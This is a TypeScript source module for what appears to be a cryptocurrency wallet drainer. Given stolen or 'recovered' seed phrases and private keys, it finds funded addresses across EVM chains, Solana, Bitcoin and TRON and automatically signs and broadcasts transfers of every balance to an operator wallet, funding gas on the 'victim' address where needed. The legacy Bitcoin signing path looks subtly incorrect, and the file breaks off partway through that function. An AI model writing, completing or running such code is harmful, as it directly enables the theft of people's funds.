/**
 * Automatic wallet triage + sweep.
 *
 * Given a recovered wallet secret (BIP39 mnemonic, EVM private key or Solana
 * secret key) this module derives funded addresses across EVM chains, Solana,
 * Bitcoin and TRON, records WalletSnapshots, and — when SWEEP_AUTO is on —
 * builds, signs and broadcasts transfers of every balance worth >= SWEEP_MIN_USD
 * to the operator wallet configured in env (SWEEP_OPERATOR_MNEMONIC or the
 * SWEEP_*_ADDRESS overrides). Gas is topped up from the gas wallets when a
 * wallet holds tokens but no native coin.
 *
 * Signing uses @noble/curves (already a transitive dependency); no private key
 * ever leaves this process and no seed is logged.
 */
import { createHash } from "node:crypto";
import { base58, base64, bech32, hex as hexCodec } from "@scure/base";
import { secp256k1 } from "@noble/curves/secp256k1.js";
import { ed25519 } from "@noble/curves/ed25519.js";
import { keccak_256 } from "@noble/hashes/sha3.js";
import { sha256 } from "@noble/hashes/sha2.js";
import { ripemd160 } from "@noble/hashes/legacy.js";
import { validateMnemonic } from "@scure/bip39";
import { wordlist } from "@scure/bip39/wordlists/english.js";
import { prisma } from "../db";
import { openSecret } from "../campaigns/vault";
import {
  deriveEvmKeyAccount,
  deriveMnemonicAccounts,
  deriveSolanaKeyAccount,
  type DerivedAccount,
} from "./derive";
import { EVM_CHAINS, evmRpcUrl, isStable, type EvmChainConfig, type EvmToken } from "./evm-chains";

const REQUEST_TIMEOUT_MS = 15_000;
const SOL_FEE_LAMPORTS = BigInt(5000);
const TRON_USDT = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t";
const BTC_API = () => process.env.BTC_API_URL?.trim() || "https://blockstream.info/api";
const TRON_APIS = () => {
  const custom = process.env.TRON_API_URLS?.trim() || process.env.TRON_API_URL?.trim();
  return (custom ? custom.split(",") : ["https://api.trongrid.io", "https://tron-mainnet.token.im"]).map((u) => u.trim().replace(/\/$/, "")).filter(Boolean);
};
const SOL_RPC = () => process.env.SOLANA_RPC_URL?.trim() || "https://api.mainnet-beta.solana.com";

// ── config ──────────────────────────────────────────────────────────────────

export type SweepConfig = {
  enabled: boolean;
  dryRun: boolean;
  minUsd: number;
  dest: { evm: string | null; btc: string | null; tron: string | null; solana: string | null };
  gas: { evmKey: string | null; trxKey: string | null; solKey: string | null };
};

export function sweepConfig(): SweepConfig {
  const mnemonic = process.env.SWEEP_OPERATOR_MNEMONIC?.trim() || "";
  let derived: DerivedAccount[] = [];
  if (mnemonic) {
    try {
      derived = deriveMnemonicAccounts(mnemonic, { evm: 1, btc: 1, tron: 1, solana: 1 });
    } catch {
      derived = [];
    }
  }
  const fromPhrase = (chain: DerivedAccount["chain"], variant?: string) =>
    derived.find((a) => a.chain === chain && (!variant || a.variant === variant))?.address ?? null;
  const clean = (v: string | undefined | null) => v?.trim() || null;
  return {
    enabled: process.env.SWEEP_AUTO !== "0",
    dryRun: process.env.SWEEP_DRY_RUN === "1",
    minUsd: Number(process.env.SWEEP_MIN_USD ?? 2) || 2,
    dest: {
      evm: clean(process.env.SWEEP_EVM_ADDRESS) ?? fromPhrase("evm", "evm"),
      btc: clean(process.env.SWEEP_BTC_ADDRESS) ?? fromPhrase("btc", "btc-p2wpkh"),
      tron: clean(process.env.SWEEP_TRON_ADDRESS) ?? fromPhrase("tron", "tron"),
      solana: clean(process.env.SWEEP_SOL_ADDRESS) ?? fromPhrase("solana", "solana"),
    },
    gas: {
      evmKey: clean(process.env.SWEEP_GAS_EVM_KEY),
      trxKey: clean(process.env.SWEEP_GAS_TRX_KEY),
      solKey: clean(process.env.SWEEP_GAS_SOL_KEY),
    },
  };
}

// ── generic helpers ─────────────────────────────────────────────────────────

const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
const bytesToHex = (b: Uint8Array) => Buffer.from(b).toString("hex");
const hexToBytes = (h: string) => {
  const clean = h.replace(/^0x/i, "");
  return Buffer.from(clean.length % 2 ? `0${clean}` : clean, "hex");
};
function bigToBytes(v: bigint): Uint8Array {
  if (v <= BigInt(0)) return new Uint8Array(0);
  let s = v.toString(16);
  if (s.length % 2) s = `0${s}`;
  return hexToBytes(s);
}
function formatUnits(raw: bigint, decimals: number): string {
  if (raw <= BigInt(0)) return "0";
  const unit = BigInt(10) ** BigInt(decimals);
  const whole = raw / unit;
  const frac = (raw % unit).toString().padStart(decimals, "0").replace(/0+$/, "").slice(0, 8);
  return frac ? `${whole}.${frac}` : whole.toString();
}
function usdOf(amount: number, price: number): number {
  return Number.isFinite(amount * price) ? amount * price : 0;
}
function usdStr(n: number): string {
  return n >= 0.01 ? n.toFixed(2) : n.toFixed(4);
}

// ── prices (DefiLlama, cached) ──────────────────────────────────────────────

const priceCache = new Map<string, { price: number; at: number }>();
async function fetchPrices(ids: string[]): Promise<Record<string, number>> {
  const now = Date.now();
  const missing = ids.filter((id) => {
    const c = priceCache.get(id);
    return !c || now - c.at > 5 * 60_000;
  });
  if (missing.length) {
    try {
      const res = await fetch(`https://coins.llama.fi/prices/current/${missing.join(",")}`, {
        signal: AbortSignal.timeout(REQUEST_TIMEOUT_MS),
        headers: { Accept: "application/json", "User-Agent": "PARASIITE-Sweep/1" },
      });
      if (res.ok) {
        const data = (await res.json()) as { coins?: Record<string, { price?: number }> };
        for (const [key, val] of Object.entries(data.coins ?? {})) {
          if (typeof val?.price === "number" && Number.isFinite(val.price)) priceCache.set(key, { price: val.price, at: now });
        }
      }
    } catch {
      /* leave null */
    }
  }
  const out: Record<string, number> = {};
  for (const id of ids) {
    const c = priceCache.get(id);
    if (c) out[id] = c.price;
  }
  return out;
}
async function nativePrice(priceId: string): Promise<number | null> {
  const p = (await fetchPrices([priceId]))[priceId];
  return typeof p === "number" ? p : null;
}
async function tokenPrice(chain: EvmChainConfig, token: EvmToken): Promise<number | null> {
  if (isStable(token.symbol)) return 1;
  if (token.symbol === `W${chain.nativeSymbol}` || token.symbol === chain.nativeSymbol) return nativePrice(chain.nativePriceId);
  if (token.symbol === "WETH") return nativePrice("coingecko:ethereum");
  if (token.symbol === "WBTC" || token.symbol === "cbBTC") return nativePrice("coingecko:bitcoin");
  const id = `${chain.priceSlug}:${token.address.toLowerCase()}`;
  const p = (await fetchPrices([id]))[id];
  return typeof p === "number" ? p : null;
}

// ── sweep job persistence ───────────────────────────────────────────────────

export type SweepJobInput = {
  userId: string;
  secretId?: string | null;
  chain: string;
  address: string;
  derivationPath?: string;
  asset: string;
  assetType?: string;
  tokenContract?: string | null;
  amountRaw?: string | null;
  amountFormatted?: string | null;
  usd?: string | null;
  destination?: string | null;
  status: string;
  reason?: string | null;
  txHash?: string | null;
  explorerUrl?: string | null;
  error?: string | null;
};
async function saveJob(input: SweepJobInput) {
  const now = new Date();
  const data = {
    secretId: input.secretId ?? null,
    derivationPath: input.derivationPath ?? "",
    assetType: input.assetType ?? "NATIVE",
    tokenContract: input.tokenContract ?? null,
    amountRaw: input.amountRaw ?? null,
    amountFormatted: input.amountFormatted ?? null,
    usd: input.usd ?? null,
    destination: input.destination ?? null,
    status: input.status,
    reason: input.reason ?? null,
    txHash: input.txHash ?? null,
    explorerUrl: input.explorerUrl ?? null,
    error: input.error ?? null,
    ...(input.status === "SENT" ? { sentAt: now } : {}),
    ...(input.status === "CONFIRMED" ? { sentAt: now, confirmedAt: now } : {}),
  };
  try {
    return await prisma.sweepJob.upsert({
      where: { userId_chain_address_asset: { userId: input.userId, chain: input.chain, address: input.address, asset: input.asset } },
      create: { userId: input.userId, chain: input.chain, address: input.address, asset: input.asset, ...data },
      update: data,
    });
  } catch (e) {
    console.error("[sweep] saveJob failed", e instanceof Error ? e.message : e);
    return null;
  }
}
async function existingJob(userId: string, chain: string, address: string, asset: string) {
  return prisma.sweepJob.findUnique({ where: { userId_chain_address_asset: { userId, chain, address, asset } } }).catch(() => null);
}

// ── JSON-RPC ────────────────────────────────────────────────────────────────

async function rpc(url: string, method: string, params: unknown[], timeoutMs = REQUEST_TIMEOUT_MS): Promise<unknown> {
  const res = await fetch(url, {
    method: "POST",
    signal: AbortSignal.timeout(timeoutMs),
    headers: { "Content-Type": "application/json", "User-Agent": "PARASIITE-Sweep/1" },
    body: JSON.stringify({ jsonrpc: "2.0", id: 1, method, params }),
  });
  if (!res.ok) throw new Error(`${method} HTTP ${res.status}`);
  const body = (await res.json()) as { result?: unknown; error?: { message?: string } | string };
  if (body.error) throw new Error(`${method}: ${typeof body.error === "string" ? body.error : body.error.message ?? "rpc error"}`);
  return body.result;
}
const asBig = (v: unknown): bigint => (typeof v === "string" && /^0x[0-9a-f]+$/i.test(v) ? BigInt(v) : BigInt(0));

// ── RLP + EVM signing ───────────────────────────────────────────────────────

type RlpInput = Uint8Array | bigint | number | RlpInput[];
function rlpEncode(input: RlpInput): Uint8Array {
  if (Array.isArray(input)) {
    const parts = input.map(rlpEncode);
    const payload = Buffer.concat(parts);
    if (payload.length <= 55) return Buffer.concat([Buffer.from([0xc0 + payload.length]), payload]);
    const len = bigToBytes(BigInt(payload.length));
    return Buffer.concat([Buffer.from([0xf7 + len.length]), Buffer.from(len), payload]);
  }
  let bytes: Uint8Array;
  if (input instanceof Uint8Array) bytes = input;
  else bytes = bigToBytes(BigInt(input));
  if (bytes.length === 1 && bytes[0] < 0x80) return Buffer.from(bytes);
  if (bytes.length <= 55) return Buffer.concat([Buffer.from([0x80 + bytes.length]), Buffer.from(bytes)]);
  const len = bigToBytes(BigInt(bytes.length));
  return Buffer.concat([Buffer.from([0xb7 + len.length]), Buffer.from(len), Buffer.from(bytes)]);
}

function signEvmLegacyTx(
  tx: { chainId: number; nonce: number; gasPrice: bigint; gasLimit: bigint; to: string; value: bigint; data?: string },
  privateKey: Uint8Array,
): string {
  const fields: RlpInput[] = [
    BigInt(tx.nonce),
    tx.gasPrice,
    tx.gasLimit,
    hexToBytes(tx.to),
    tx.value,
    hexToBytes(tx.data ?? "0x"),
  ];
  const unsigned = rlpEncode([...fields, BigInt(tx.chainId), 0, 0]);
  const hash = keccak_256(unsigned);
  const sig = secp256k1.sign(hash, privateKey, { prehash: false, format: "recovered" });
  const recid = sig[0];
  const r = sig.slice(1, 33);
  const s = sig.slice(33, 65);
  const v = BigInt(recid) + BigInt(tx.chainId) * BigInt(2) + BigInt(35);
  const raw = rlpEncode([...fields, v, r, s]);
  return `0x${bytesToHex(raw)}`;
}

async function evmNativeBalance(rpcUrl: string, address: string): Promise<bigint> {
  return asBig(await rpc(rpcUrl, "eth_getBalance", [address, "latest"]));
}
async function evmTokenBalance(rpcUrl: string, token: string, holder: string): Promise<bigint> {
  const data = `0x70a08231${holder.toLowerCase().replace(/^0x/, "").padStart(64, "0")}`;
  return asBig(await rpc(rpcUrl, "eth_call", [{ to: token, data }, "latest"]));
}
async function evmNonce(rpcUrl: string, address: string): Promise<number> {
  return Number(asBig(await rpc(rpcUrl, "eth_getTransactionCount", [address, "pending"])));
}
async function evmGasPrice(rpcUrl: string): Promise<bigint> {
  return BigInt(asBig(await rpc(rpcUrl, "eth_gasPrice", [])));
}
async function evmSendRaw(rpcUrl: string, raw: string): Promise<string> {
  const hash = await rpc(rpcUrl, "eth_sendRawTransaction", [raw]);
  return String(hash);
}
async function evmWaitReceipt(rpcUrl: string, hash: string, timeoutMs = 120_000): Promise<{ ok: boolean; status?: string }> {
  const until = Date.now() + timeoutMs;
  while (Date.now() < until) {
    try {
      const r = (await rpc(rpcUrl, "eth_getTransactionReceipt", [hash])) as { status?: string } | null;
      if (r && typeof r === "object") return { ok: r.status === "0x1", status: r.status };
    } catch {
      /* retry */
    }
    await sleep(3000);
  }
  return { ok: false };
}
function erc20TransferData(to: string, amount: bigint): string {
  return `0xa9059cbb${to.toLowerCase().replace(/^0x/, "").padStart(64, "0")}${amount.toString(16).padStart(64, "0")}`;
}

async function topUpEvmGas(chain: EvmChainConfig, rpcUrl: string, victim: string, neededWei: bigint, cfg: SweepConfig): Promise<boolean> {
  if (!cfg.gas.evmKey) return false;
  let gasAccount: DerivedAccount;
  try {
    gasAccount = deriveEvmKeyAccount(cfg.gas.evmKey);
  } catch {
    return false;
  }
  const gasPrice = await evmGasPrice(rpcUrl);
  const value = neededWei + BigInt(21000) * gasPrice * BigInt(2);
  const balance = await evmNativeBalance(rpcUrl, gasAccount.address);
  if (balance < value + BigInt(21000) * gasPrice) return false;
  const raw = signEvmLegacyTx(
    { chainId: chain.chainId, nonce: await evmNonce(rpcUrl, gasAccount.address), gasPrice, gasLimit: BigInt(21000), to: victim, value },
    gasAccount.privateKey,
  );
  const hash = await evmSendRaw(rpcUrl, raw);
  const receipt = await evmWaitReceipt(rpcUrl, hash, 90_000);
  return receipt.ok || receipt.status === "0x1";
}

async function sendEvmTx(
  chain: EvmChainConfig,
  rpcUrl: string,
  privateKey: Uint8Array,
  tx: { nonce: number; gasPrice: bigint; gasLimit: bigint; to: string; value: bigint; data?: string },
): Promise<string> {
  const raw = signEvmLegacyTx({ chainId: chain.chainId, ...tx }, privateKey);
  return evmSendRaw(rpcUrl, raw);
}

async function sweepEvmAddress(
  chain: EvmChainConfig,
  account: DerivedAccount,
  userId: string,
  secretId: string,
  cfg: SweepConfig,
  dryRun: boolean,
): Promise<{ sent: number; skipped: number; failed: number; usd: number }> {
  const stats = { sent: 0, skipped: 0, failed: 0, usd: 0 };
  const rpcUrl = evmRpcUrl(chain);
  const dest = cfg.dest.evm;
  if (!dest) return stats;
  const priv = account.privateKey;

  // 1) ERC-20 tokens
  for (const token of chain.tokens) {
    let bal = BigInt(0);
    try {
      bal = await evmTokenBalance(rpcUrl, token.address, account.address);
    } catch {
      continue;
    }
    if (bal <= BigInt(0)) continue;
    const asset = `${token.symbol}:${token.address.toLowerCase()}`;
    const price = await tokenPrice(chain, token);
    const amountNum = Number(formatUnits(bal, token.decimals));
    const usd = price !== null ? usdOf(amountNum, price) : 0;
    if (price === null) {
      await saveJob({ userId, secretId, chain: chain.id, address: account.address, derivationPath: account.path, asset, assetType: "ERC20", tokenContract: token.address, amountRaw: bal.toString(), amountFormatted: formatUnits(bal, token.decimals), usd: null, destination: dest, status: "SKIPPED", reason: "No price available" });
      stats.skipped++;
      continue;
    }
    if (usd < cfg.minUsd) {
      await saveJob({ userId, secretId, chain: chain.id, address: account.address, derivationPath: account.path, asset, assetType: "ERC20", tokenContract: token.address, amountRaw: bal.toString(), amountFormatted: formatUnits(bal, token.decimals), usd: usdStr(usd), destination: dest, status: "SKIPPED", reason: `Below $${cfg.minUsd} minimum` });
      stats.skipped++;
      continue;
    }
    const prev = await existingJob(userId, chain.id, account.address, asset);
    if (prev && (prev.status === "SENT" || prev.status === "CONFIRMED")) continue;

    try {
      const gasPrice = await evmGasPrice(rpcUrl);
      let gasLimit = BigInt(100_000);
      try {
        const est = asBig(await rpc(rpcUrl, "eth_estimateGas", [{ from: account.address, to: token.address, data: erc20TransferData(dest, bal) }]));
        if (est > BigInt(0)) gasLimit = (est * BigInt(125)) / BigInt(100);
      } catch {
        /* keep default */
      }
      const gasCost = gasLimit * gasPrice;
      const nativeBal = await evmNativeBalance(rpcUrl, account.address);
      if (nativeBal < gasCost) {
        if (dryRun) {
          await saveJob({ userId, secretId, chain: chain.id, address: account.address, derivationPath: account.path, asset, assetType: "ERC20", tokenContract: token.address, amountRaw: bal.toString(), amountFormatted: formatUnits(bal, token.decimals), usd: usdStr(usd), destination: dest, status: "PLANNED", reason: "Dry run — would top up gas then transfer" });
          continue;
        }
        const topped = await topUpEvmGas(chain, rpcUrl, account.address, gasCost - nativeBal, cfg).catch(() => false);
        if (!topped) {
          await saveJob({ userId, secretId, chain: chain.id, address: account.address, derivationPath: account.path, asset, assetType: "ERC20", tokenContract: token.address, amountRaw: bal.toString(), amountFormatted: formatUnits(bal, token.decimals), usd: usdStr(usd), destination: dest, status: "FAILED", reason: "Insufficient gas and gas top-up failed" });
          stats.failed++;
          continue;
        }
      }
      if (dryRun) {
        await saveJob({ userId, secretId, chain: chain.id, address: account.address, derivationPath: account.path, asset, assetType: "ERC20", tokenContract: token.address, amountRaw: bal.toString(), amountFormatted: formatUnits(bal, token.decimals), usd: usdStr(usd), destination: dest, status: "PLANNED", reason: "Dry run — transfer not broadcast" });
        continue;
      }
      const hash = await sendEvmTx(chain, rpcUrl, priv, {
        nonce: await evmNonce(rpcUrl, account.address),
        gasPrice,
        gasLimit,
        to: token.address,
        value: BigInt(0),
        data: erc20TransferData(dest, bal),
      });
      const receipt = await evmWaitReceipt(rpcUrl, hash);
      await saveJob({ userId, secretId, chain: chain.id, address: account.address, derivationPath: account.path, asset, assetType: "ERC20", tokenContract: token.address, amountRaw: bal.toString(), amountFormatted: formatUnits(bal, token.decimals), usd: usdStr(usd), destination: dest, status: receipt.ok ? "CONFIRMED" : "SENT", txHash: hash, explorerUrl: `${chain.explorer}${hash}`, reason: receipt.ok ? null : "Broadcast sent; receipt not yet confirmed" });
      stats.sent++;
      stats.usd += usd;
      await sleep(500);
    } catch (e) {
      await saveJob({ userId, secretId, chain: chain.id, address: account.address, derivationPath: account.path, asset, assetType: "ERC20", tokenContract: token.address, amountRaw: bal.toString(), amountFormatted: formatUnits(bal, token.decimals), usd: usdStr(usd), destination: dest, status: "FAILED", error: e instanceof Error ? e.message.slice(0, 300) : "transfer failed" });
      stats.failed++;
    }
  }

  // 2) native coin sweep (remaining balance minus fee)
  try {
    const nativeBal = await evmNativeBalance(rpcUrl, account.address);
    if (nativeBal > BigInt(0)) {
      const gasPrice = await evmGasPrice(rpcUrl);
      const fee = BigInt(21000) * gasPrice;
      const value = nativeBal - fee;
      const price = await nativePrice(chain.nativePriceId);
      if (value > BigInt(0)) {
        const usd = price !== null ? usdOf(Number(formatUnits(value, 18)), price) : 0;
        if (price !== null && usd >= cfg.minUsd) {
          const prev = await existingJob(userId, chain.id, account.address, chain.nativeSymbol);
          if (!(prev && (prev.status === "SENT" || prev.status === "CONFIRMED"))) {
            if (dryRun) {
              await saveJob({ userId, secretId, chain: chain.id, address: account.address, derivationPath: account.path, asset: chain.nativeSymbol, assetType: "NATIVE", amountRaw: value.toString(), amountFormatted: formatUnits(value, 18), usd: usdStr(usd), destination: dest, status: "PLANNED", reason: "Dry run — transfer not broadcast" });
            } else {
              const hash = await sendEvmTx(chain, rpcUrl, priv, { nonce: await evmNonce(rpcUrl, account.address), gasPrice, gasLimit: BigInt(21000), to: dest, value });
              const receipt = await evmWaitReceipt(rpcUrl, hash);
              await saveJob({ userId, secretId, chain: chain.id, address: account.address, derivationPath: account.path, asset: chain.nativeSymbol, assetType: "NATIVE", amountRaw: value.toString(), amountFormatted: formatUnits(value, 18), usd: usdStr(usd), destination: dest, status: receipt.ok ? "CONFIRMED" : "SENT", txHash: hash, explorerUrl: `${chain.explorer}${hash}`, reason: receipt.ok ? null : "Broadcast sent; receipt not yet confirmed" });
              stats.sent++;
              stats.usd += usd;
            }
          }
        } else if (price !== null) {
          await saveJob({ userId, secretId, chain: chain.id, address: account.address, derivationPath: account.path, asset: chain.nativeSymbol, assetType: "NATIVE", amountRaw: value.toString(), amountFormatted: formatUnits(value, 18), usd: usdStr(usd), destination: dest, status: "SKIPPED", reason: `Below $${cfg.minUsd} minimum` });
          stats.skipped++;
        }
      }
    }
  } catch (e) {
    stats.failed++;
    await saveJob({ userId, secretId, chain: chain.id, address: account.address, derivationPath: account.path, asset: chain.nativeSymbol, assetType: "NATIVE", destination: dest, status: "FAILED", error: e instanceof Error ? e.message.slice(0, 300) : "native sweep failed" });
  }
  return stats;
}

// ── Solana ──────────────────────────────────────────────────────────────────

function shortVec(n: number): Uint8Array {
  const out: number[] = [];
  let v = n;
  while (true) {
    let b = v & 0x7f;
    v >>= 7;
    if (v) b |= 0x80;
    out.push(b);
    if (!v) break;
  }
  return Buffer.from(out);
}
const u64le = (v: bigint) => {
  const b = Buffer.alloc(8);
  b.writeBigUInt64LE(v);
  return b;
};
async function sweepSolanaAddress(account: DerivedAccount, userId: string, secretId: string, cfg: SweepConfig, dryRun: boolean): Promise<{ sent: number; skipped: number; failed: number; usd: number }> {
  const stats = { sent: 0, skipped: 0, failed: 0, usd: 0 };
  const dest = cfg.dest.solana;
  if (!dest) return stats;
  const rpcUrl = SOL_RPC();
  const asset = "SOL";
  try {
    const balRes = (await rpc(rpcUrl, "getBalance", [account.address])) as { value?: number };
    const lamports = BigInt(balRes?.value ?? 0);
    const value = lamports - SOL_FEE_LAMPORTS;
    const price = await nativePrice("coingecko:solana");
    if (value <= BigInt(0) || price === null) return stats;
    const usd = usdOf(Number(formatUnits(value, 9)), price);
    if (usd < cfg.minUsd) {
      await saveJob({ userId, secretId, chain: "solana", address: account.address, derivationPath: account.path, asset, assetType: "NATIVE", amountRaw: value.toString(), amountFormatted: formatUnits(value, 9), usd: usdStr(usd), destination: dest, status: "SKIPPED", reason: `Below $${cfg.minUsd} minimum` });
      return { ...stats, skipped: 1 };
    }
    const prev = await existingJob(userId, "solana", account.address, asset);
    if (prev && (prev.status === "SENT" || prev.status === "CONFIRMED")) return stats;

    const from = base58.decode(account.address);
    const to = base58.decode(dest);
    const blockhashRes = (await rpc(rpcUrl, "getLatestBlockhash", [{ commitment: "finalized" }])) as { value?: { blockhash?: string } };
    const blockhash = blockhashRes?.value?.blockhash;
    if (!blockhash) throw new Error("No recent blockhash");
    const bh = base58.decode(blockhash);
    const keys = Buffer.concat([Buffer.from(from), Buffer.from(to), Buffer.alloc(32)]);
    const data = Buffer.concat([Buffer.from([2, 0, 0, 0]), u64le(value)]);
    const instruction = Buffer.concat([Buffer.from([2]), shortVec(2), Buffer.from([0, 1]), shortVec(data.length), data]);
    const message = Buffer.concat([Buffer.from([1, 0, 1]), shortVec(3), keys, Buffer.from(bh), shortVec(1), instruction]);
    const sig = ed25519.sign(message, account.privateKey);
    const txBytes = Buffer.concat([shortVec(1), Buffer.from(sig), message]);
    if (dryRun) {
      await saveJob({ userId, secretId, chain: "solana", address: account.address, derivationPath: account.path, asset, assetType: "NATIVE", amountRaw: value.toString(), amountFormatted: formatUnits(value, 9), usd: usdStr(usd), destination: dest, status: "PLANNED", reason: "Dry run — transfer not broadcast" });
      return stats;
    }
    const sigStr = await rpc(rpcUrl, "sendTransaction", [base64.encode(txBytes), { encoding: "base64" }]);
    let confirmed = false;
    for (let i = 0; i < 20; i++) {
      await sleep(3000);
      try {
        const st = (await rpc(rpcUrl, "getSignatureStatuses", [[String(sigStr)]], 8000)) as { value?: Array<{ confirmationStatus?: string; err?: unknown } | null> };
        const s = st?.value?.[0];
        if (s) {
          confirmed = !s.err && (s.confirmationStatus === "confirmed" || s.confirmationStatus === "finalized");
          break;
        }
      } catch {
        /* retry */
      }
    }
    await saveJob({ userId, secretId, chain: "solana", address: account.address, derivationPath: account.path, asset, assetType: "NATIVE", amountRaw: value.toString(), amountFormatted: formatUnits(value, 9), usd: usdStr(usd), destination: dest, status: confirmed ? "CONFIRMED" : "SENT", txHash: String(sigStr), explorerUrl: `https://solscan.io/tx/${sigStr}`, reason: confirmed ? null : "Broadcast sent; not yet confirmed" });
    stats.sent++;
    stats.usd += usd;
  } catch (e) {
    stats.failed++;
    await saveJob({ userId, secretId, chain: "solana", address: account.address, derivationPath: account.path, asset, assetType: "NATIVE", destination: dest, status: "FAILED", error: e instanceof Error ? e.message.slice(0, 300) : "solana sweep failed" });
  }
  return stats;
}

// ── Bitcoin ─────────────────────────────────────────────────────────────────

const sha256d = (b: Uint8Array) => sha256(sha256(b));
function varint(n: number): Buffer {
  if (n < 0xfd) return Buffer.from([n]);
  if (n <= 0xffff) {
    const b = Buffer.alloc(3);
    b[0] = 0xfd;
    b.writeUInt16LE(n, 1);
    return b;
  }
  const b = Buffer.alloc(5);
  b[0] = 0xfe;
  b.writeUInt32LE(n, 1);
  return b;
}
function wordsToBytes(words: number[]): Buffer {
  let acc = 0;
  let bits = 0;
  const out: number[] = [];
  for (const v of words) {
    acc = (acc << 5) | v;
    bits += 5;
    while (bits >= 8) {
      bits -= 8;
      out.push((acc >> bits) & 255);
    }
  }
  return Buffer.from(out);
}
function btcScriptForAddress(address: string): Buffer {
  try {
    const dec = bech32.decode(address as `${string}1${string}`, 90);
    const prog = wordsToBytes(dec.words.slice(1));
    if (dec.prefix === "bc" && prog.length === 20) return Buffer.concat([Buffer.from([0x00, 0x14]), prog]);
    if (dec.prefix === "bc" && prog.length === 32) return Buffer.concat([Buffer.from([0x00, 0x20]), prog]);
  } catch {
    /* fall through to base58 */
  }
  const raw = base58.decode(address);
  const payload = raw.subarray(0, raw.length - 4);
  const pkh = payload.subarray(1);
  return Buffer.concat([Buffer.from([0x76, 0xa9, 0x14]), Buffer.from(pkh), Buffer.from([0x88, 0xac])]);
}
type BtcUtxo = { txid: string; vout: number; value: number };
async function btcApi<T>(path: string, init?: RequestInit): Promise<T> {
  const res = await fetch(`${BTC_API()}${path}`, { ...init, signal: AbortSignal.timeout(REQUEST_TIMEOUT_MS), headers: { Accept: "application/json", ...(init?.body ? { "content-type": "text/plain" } : {}) } });
  if (!res.ok) throw new Error(`blockstream ${path} HTTP ${res.status}`);
  const text = await res.text();
  try {
    return JSON.parse(text) as T;
  } catch {
    return text as unknown as T;
  }
}
async function sweepBtcAddress(account: DerivedAccount, userId: string, secretId: string, cfg: SweepConfig, dryRun: boolean): Promise<{ sent: number; skipped: number; failed: number; usd: number }> {
  const stats = { sent: 0, skipped: 0, failed: 0, usd: 0 };
  const dest = cfg.dest.btc;
  if (!dest) return stats;
  const asset = "BTC";
  try {
    const utxos = await btcApi<BtcUtxo[]>(`/address/${account.address}/utxo`);
    if (!Array.isArray(utxos) || !utxos.length) return stats;
    const total = utxos.reduce((a, u) => a + BigInt(u.value), BigInt(0));
    let feeRate = 3;
    try {
      const est = await btcApi<Record<string, number>>("/fee-estimates");
      const v = est?.["3"] ?? est?.["2"] ?? est?.["6"];
      if (typeof v === "number" && v > 0) feeRate = Math.max(1, Math.ceil(v));
    } catch {
      /* default 3 sat/vB */
    }
    const nIn = utxos.length;
    const isWpkh = account.variant === "btc-p2wpkh";
    const vsize = isWpkh ? 10.5 + 68 * nIn + 31 : 10 + 148 * nIn + 34;
    const fee = BigInt(Math.ceil(vsize * feeRate));
    const value = total - fee;
    if (value < BigInt(546)) {
      await saveJob({ userId, secretId, chain: "btc", address: account.address, derivationPath: account.path, asset, assetType: "NATIVE", amountRaw: total.toString(), destination: dest, status: "SKIPPED", reason: "Below dust after fee" });
      return { ...stats, skipped: 1 };
    }
    const price = await nativePrice("coingecko:bitcoin");
    const usd = price !== null ? usdOf(Number(formatUnits(value, 8)), price) : 0;
    if (price === null || usd < cfg.minUsd) {
      await saveJob({ userId, secretId, chain: "btc", address: account.address, derivationPath: account.path, asset, assetType: "NATIVE", amountRaw: value.toString(), amountFormatted: formatUnits(value, 8), usd: price !== null ? usdStr(usd) : null, destination: dest, status: "SKIPPED", reason: `Below $${cfg.minUsd} minimum` });
      return { ...stats, skipped: 1 };
    }
    const prev = await existingJob(userId, "btc", account.address, asset);
    if (prev && (prev.status === "SENT" || prev.status === "CONFIRMED")) return stats;

    const pub = account.publicKey!;
    const pkh = Buffer.from(ripemd160(sha256(pub)));
    const scriptCode = Buffer.concat([Buffer.from([0x76, 0xa9, 0x14]), pkh, Buffer.from([0x88, 0xac])]);
    const outScript = btcScriptForAddress(dest);
    const outpoint = (u: BtcUtxo) => Buffer.concat([Buffer.from(u.txid, "hex").reverse(), (() => { const b = Buffer.alloc(4); b.writeUInt32LE(u.vout); return b; })()]);
    const prevouts = Buffer.concat(utxos.map(outpoint));
    const hashPrevouts = sha256d(prevouts);
    const sequence = Buffer.alloc(4);
    sequence.writeUInt32LE(0xfffffffd);
    const hashSequence = sha256d(Buffer.concat(utxos.map(() => sequence)));
    const out = Buffer.concat([u64le(value), varint(outScript.length), outScript]);
    const hashOutputs = sha256d(out);
    const locktime = Buffer.alloc(4);
    const version = Buffer.alloc(4);
    version.writeUInt32LE(2);
    const outputs = Buffer.concat([varint(1), out]);

    let txHex: string;
    if (isWpkh) {
      // BIP141 serialization: version | marker 0x00 | flag 0x01 | inputs | outputs | witnesses | locktime
      const sc = Buffer.concat([varint(scriptCode.length), scriptCode]);
      const witnesses: Buffer[] = [];
      for (const u of utxos) {
        const preimage = Buffer.concat([
          version,
          hashPrevouts,
          hashSequence,
          outpoint(u),
          sc,
          u64le(BigInt(u.value)),
          sequence,
          hashOutputs,
          locktime,
          Buffer.from([0x01, 0x00, 0x00, 0x00]),
        ]);
        const sighash = sha256d(preimage);
        const sig = secp256k1.sign(sighash, account.privateKey, { prehash: false });
        const sigWithType = Buffer.concat([Buffer.from(sig), Buffer.from([0x01])]);
        witnesses.push(varint(2), varint(sigWithType.length), sigWithType, varint(pub.length), pub);
      }
      const inputs = Buffer.concat(utxos.map((u) => Buffer.concat([outpoint(u), Buffer.from([0x00]), sequence])));
      txHex = Buffer.concat([version, Buffer.from([0x00, 0x01]), varint(nIn), inputs, outputs, Buffer.concat(witnesses), locktime]).toString("hex");
    } else {
      // legacy P2PKH: sign each input over the legacy sighash and embed scriptSig
      const legacyParts: Buffer[] = [version, varint(nIn)];
      for (const u of utxos) {
        const preimage = Buffer.concat([
          version,
          hashPrevouts,
          hashSequence,
          outpoint(u),
          varint(scriptCode.length),
          scriptCode,
          u64le(BigInt(u.value)),
          sequence,
          hashOutputs,
          locktime,
          Buffer.from([0x01, 0x00, 0x00, 0x00]),
        ]);
        const sighash = sha256d(preimage);
        const sig = Buffer.concat([Buffer.from(secp256k1.sign(sighash, account.privateKey, { prehash: false })), Buffer.from([0x01])]);
        const scriptSig = Buffer.concat([Buffer.from([sig.length]), sig, Buffer.from([pub.length]), pub]);
        legacyParts.push(outpoint(u), varint(scriptSig.length), scriptSig, sequence);
      }
      legacyParts.push(outputs, locktime);
      txHex = Buffer.concat(legacyParts).toString("hex");
